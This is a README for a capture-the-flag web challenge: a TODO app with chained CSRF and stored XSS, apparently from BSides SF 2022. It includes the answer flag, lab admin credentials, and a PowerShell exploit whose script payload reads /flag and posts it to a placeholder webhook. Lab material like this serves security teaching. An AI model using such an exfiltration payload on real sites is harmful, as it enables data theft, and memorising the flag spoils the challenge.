# TODO List - XSS/CSRF Challenge

**Category:** Web Security  
**Difficulty:** Medium  
**Flag:** `CTF{please_keep_your_exploits_chained}`

## Overview

A web security challenge featuring a TODO list application vulnerable to CSRF and XSS attacks. Players must chain these vulnerabilities to steal the admin's flag.

## Vulnerability

The challenge demonstrates a multi-stage attack:
1. **CSRF via User-Agent Header** - Support portal processes User-Agent header as trusted input
2. **XSS in TODO Items** - TODO items are rendered without proper sanitization
3. **Admin Flag Endpoint** - `/flag` endpoint only accessible by admin user

## Attack Flow

1. Player submits a support message to the admin bot
2. Player includes malicious JavaScript in the `User-Agent` header
3. Admin bot processes the message and creates a malicious TODO in admin's account
4. When admin views their TODO list, the XSS payload executes
5. XSS fetches `/flag` endpoint and exfiltrates the flag to attacker's webhook

## Setup & Testing

### Prerequisites
- Docker Desktop
- Python 3.9+
- CTFd instance (optional, for full deployment)

### Local Testing

1. **Start the Challenge**
   ```bash
   docker-compose -f docker-compose.local.yml up -d
   ```
   - TODO App: http://localhost:3123
   - Redis: localhost:6379

2. **Start Support Portal (Admin Bot Simulator)**
   ```bash
   cd solution
   python support_portal.py
   ```
   - Support Portal: http://localhost:3124
   - Admin credentials: admin@todolist.dev / correct/horse/battery/staple/

3. **Execute the Exploit**
   
   Using PowerShell:
   ```powershell
   $headers = @{"User-Agent" = "<script>fetch('/flag').then(r=>r.text()).then(b=>fetch('https://your-webhook-url',{method:'POST',body:b}))</script>"}
   Invoke-WebRequest -Uri http://localhost:3124/message -Method POST -Headers $headers -Body "message=help&pow=c8157e80ff474182f6ece337effe4962" -ContentType "application/x-www-form-urlencoded"
   ```
   
   Or using Python:
   ```bash
   cd solution
   python sender.py --requestbin https://your-webhook-url http://localhost:3123
   ```

4. **Verify Flag**
   - Check your webhook URL for a POST request containing the flag
   - Flag: `CTF{please_keep_your_exploits_chained}`

### Deploy to CTFd

1. **Install ctfcli**
   ```bash
   pip install ctfcli
   ```

2. **Initialize and Deploy**
   ```bash
   ctf init
   ctf challenge install
   ```

## File Structure

```
├── challenge/          # Main application code
│   ├── index.py       # Flask app with TODO management
│   ├── addons.py      # Admin user setup
│   ├── config.py      # App configuration
│   ├── Dockerfile     # Production container
│   ├── keys/          # JWT keys for SSO
│   ├── static/        # JavaScript files
│   └── templates/     # HTML templates
├── solution/          # Exploit tools
│   ├── support_portal.py  # Mock admin bot
│   ├── sender.py      # Automated exploit script
│   ├── payload.html   # XSS payload template
│   └── README.md      # Solution walkthrough
├── challenge.yml      # CTFd challenge definition
└── docker-compose.local.yml  # Local testing setup
```

## Technologies

- **Backend:** Python 3.9, Flask, Redis
- **Authentication:** JWT (RS256), Argon2 password hashing
- **Session Storage:** Redis
- **Deployment:** Docker, Docker Compose

## Security Learning Points

1. **Never trust User-Agent headers** - Can contain arbitrary malicious content
2. **Sanitize all user input** - Even "internal" data from other systems
3. **Content Security Policy** - Would prevent XSS execution
4. **Re-authentication for sensitive actions** - Flag endpoint should require password re-entry
5. **CSRF tokens** - Prevent cross-origin requests

## Credits

**Source:** https://github.com/BSidesSF/ctf-2022-release/tree/main/todolist  
**Event:** BSides SF CTF 2022